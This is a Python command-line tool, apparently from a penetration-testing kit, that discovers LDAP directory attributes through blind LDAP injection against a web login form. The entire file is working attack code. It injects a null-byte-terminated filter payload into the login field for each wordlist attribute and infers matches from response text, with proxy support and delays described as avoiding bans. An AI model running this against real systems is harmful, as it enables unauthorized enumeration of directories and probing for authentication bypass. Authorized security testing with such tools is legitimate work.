#!/usr/bin/env python3
"""Discover valid LDAP attributes via a blind TRUE/FALSE oracle (LDAP injection).

Injects  *)(<attr>=*  for each candidate attribute; if the response indicates the filter matched
(the TRUE oracle), the attribute exists in the directory and is worth extracting.

Usage:
  ldap_field_discover.py -u https://host/login.php -m POST \
     --login-param login --pass-param password \
     --true "TRUE CONDITION"  [--false "Cannot login"] \
     [--wordlist attrs.txt] [--pass-value bla] [--proxy http://127.0.0.1:8080] [--delay 0.3]

Provide EITHER --true (text present when the filter matched) or --false (text present when it did NOT).
Defaults to the attribute list shipped in ../wordlists/ldap_attributes.txt. Heavy runs -> VPS.
"""
import argparse, sys, time, urllib.request, urllib.parse, urllib.error, os

DEFAULT_WL = os.path.join(os.path.dirname(__file__), "..", "wordlists", "ldap_attributes.txt")

def request(url, method, data, proxy, timeout=15):
    body = urllib.parse.urlencode(data).encode()
    handler = urllib.request.ProxyHandler({"http": proxy, "https": proxy}) if proxy else urllib.request.ProxyHandler({})
    opener = urllib.request.build_opener(handler)
    if method.upper() == "GET":
        req = urllib.request.Request(url + ("&" if "?" in url else "?") + urllib.parse.urlencode(data))
    else:
        req = urllib.request.Request(url, data=body, method="POST")
    try:
        return opener.open(req, timeout=timeout).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")
    except Exception as e:
        print(f"[!] request error: {e}", file=sys.stderr); return ""

def matched(text, true_s, false_s):
    if true_s is not None:  return true_s in text
    if false_s is not None: return false_s not in text
    return False

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("-m", "--method", default="POST")
    ap.add_argument("--login-param", default="login")
    ap.add_argument("--pass-param", default="password")
    ap.add_argument("--pass-value", default="bla")
    ap.add_argument("--true", dest="true_s", default=None, help="text present when the filter MATCHED")
    ap.add_argument("--false", dest="false_s", default=None, help="text present when it did NOT match")
    ap.add_argument("--wordlist", default=DEFAULT_WL)
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--delay", type=float, default=0.0, help="seconds between requests (avoid bans)")
    a = ap.parse_args()
    if a.true_s is None and a.false_s is None:
        ap.error("provide --true or --false so the oracle can be read")

    attrs = [l.strip() for l in open(a.wordlist) if l.strip() and not l.startswith("#")]
    found = []
    for attr in attrs:
        # (&(login=*)(<attr>=*))\x00 ...  -> tests whether <attr> exists
        payload = f"*)({attr}=*))\x00"
        data = {a.login_param: payload, a.pass_param: a.pass_value}
        text = request(a.url, a.method, data, a.proxy)
        hit = matched(text, a.true_s, a.false_s)
        sys.stdout.write(f"\r[*] {attr:<28} {'FOUND' if hit else '-    '}")
        sys.stdout.flush()
        if hit:
            found.append(attr); print()
        if a.delay: time.sleep(a.delay)
    print(f"\n[+] valid attributes: {found}")

if __name__ == "__main__":
    main()
